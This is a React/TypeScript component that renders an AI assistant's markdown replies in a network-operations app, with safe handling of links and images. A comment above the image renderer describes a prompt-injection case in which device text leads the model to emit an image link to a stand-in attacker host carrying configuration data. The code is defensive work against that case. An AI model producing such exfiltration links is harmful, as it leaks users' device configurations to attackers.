import { memo } from "react";
import ReactMarkdown, { defaultUrlTransform, type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { EntityLink } from "./EntityLink";
import { isEntityHref, parseEntityHref } from "./entityRefs";

/** Renderer overrides shared by every markdown bubble. Defined once at module
 *  scope so react-markdown doesn't see a new object identity every render. */
/** Cells holding network data (addresses, prefixes, interface names, MACs)
 *  set in mono so columns line up; words stay in the UI font. */
const NETWORK_VALUE =
  /^(?:\d{1,3}(?:\.\d{1,3}){3}(?:\/\d{1,2})?|[0-9a-f]{0,4}(?::[0-9a-f]{0,4}){2,7}(?:\/\d{1,3})?|(?:eth|gi|fa|te|xe|ge|et|lo|vlan|po|mgmt|ethernet|gigabitethernet|fastethernet|tengigabitethernet|loopback|port-channel|tunnel|serial|se)[\w/.:-]*\d|[0-9a-f]{2}(?:[:-][0-9a-f]{2}){5}|[0-9a-f]{4}(?:\.[0-9a-f]{4}){2})$/i;

function textOf(node: unknown): string {
  if (typeof node === "string" || typeof node === "number") return String(node);
  if (Array.isArray(node)) return node.map(textOf).join("");
  return "";
}

const components: Components = {
  td: ({ node: _node, children, ...props }) => (
    <td {...props} className={NETWORK_VALUE.test(textOf(children).trim()) ? "net" : undefined}>
      {children}
    </td>
  ),
  // Wide tables would otherwise blow past the bubble's max-width; give them
  // their own horizontal scroller.
  table: ({ node: _node, ...props }) => (
    <div className="md-table-wrap">
      <table {...props} />
    </div>
  ),
  // `onops://` links are references to things on the canvas (see
  // entityRefs.ts) and become clickable chips. Anything else has nowhere safe
  // to go — there is no shell bridge in the preload, and navigating would
  // replace the app itself. Show the target, don't follow it.
  a: ({ node: _node, href, children }) => {
    const entity = parseEntityHref(href);
    if (entity) return <EntityLink entity={entity}>{children}</EntityLink>;
    // Not an <a> at all: with an href, a middle-click or a drag onto the
    // window would still navigate (preventDefault only covers left-click).
    return (
      <span className="md-link" title={href}>
        {children}
      </span>
    );
  },
  // Model output can carry text from devices, so a prompt injection could
  // make it emit ![](https://attacker/?d=<config>) — which a plain <img>
  // fetches on render, no click needed. Only inline data is shown; anything
  // remote is reduced to its alt text and address.
  img: ({ node: _node, src, alt }) => {
    if (typeof src === "string" && src.startsWith("data:image/")) {
      return <img src={src} alt={alt ?? ""} />;
    }
    return (
      <span className="md-link" title={typeof src === "string" ? src : undefined}>
        [image{alt ? `: ${alt}` : ""}]
      </span>
    );
  },
};

const plugins = [remarkGfm];

/** The default transform blanks out unknown schemes, which would strip our
 *  entity references before the `a` override ever sees them. */
const urlTransform = (url: string) =>
  isEntityHref(url) ? url : defaultUrlTransform(url);

/** Assistant prose rendered as markdown. Never emits raw HTML: react-markdown
 *  drops it unless rehype-raw is installed, which it deliberately is not. */
export const Markdown = memo(function Markdown({ text }: { text: string }) {
  return (
    <div className="md">
      <ReactMarkdown
        remarkPlugins={plugins}
        components={components}
        urlTransform={urlTransform}
      >
        {text}
      </ReactMarkdown>
    </div>
  );
});
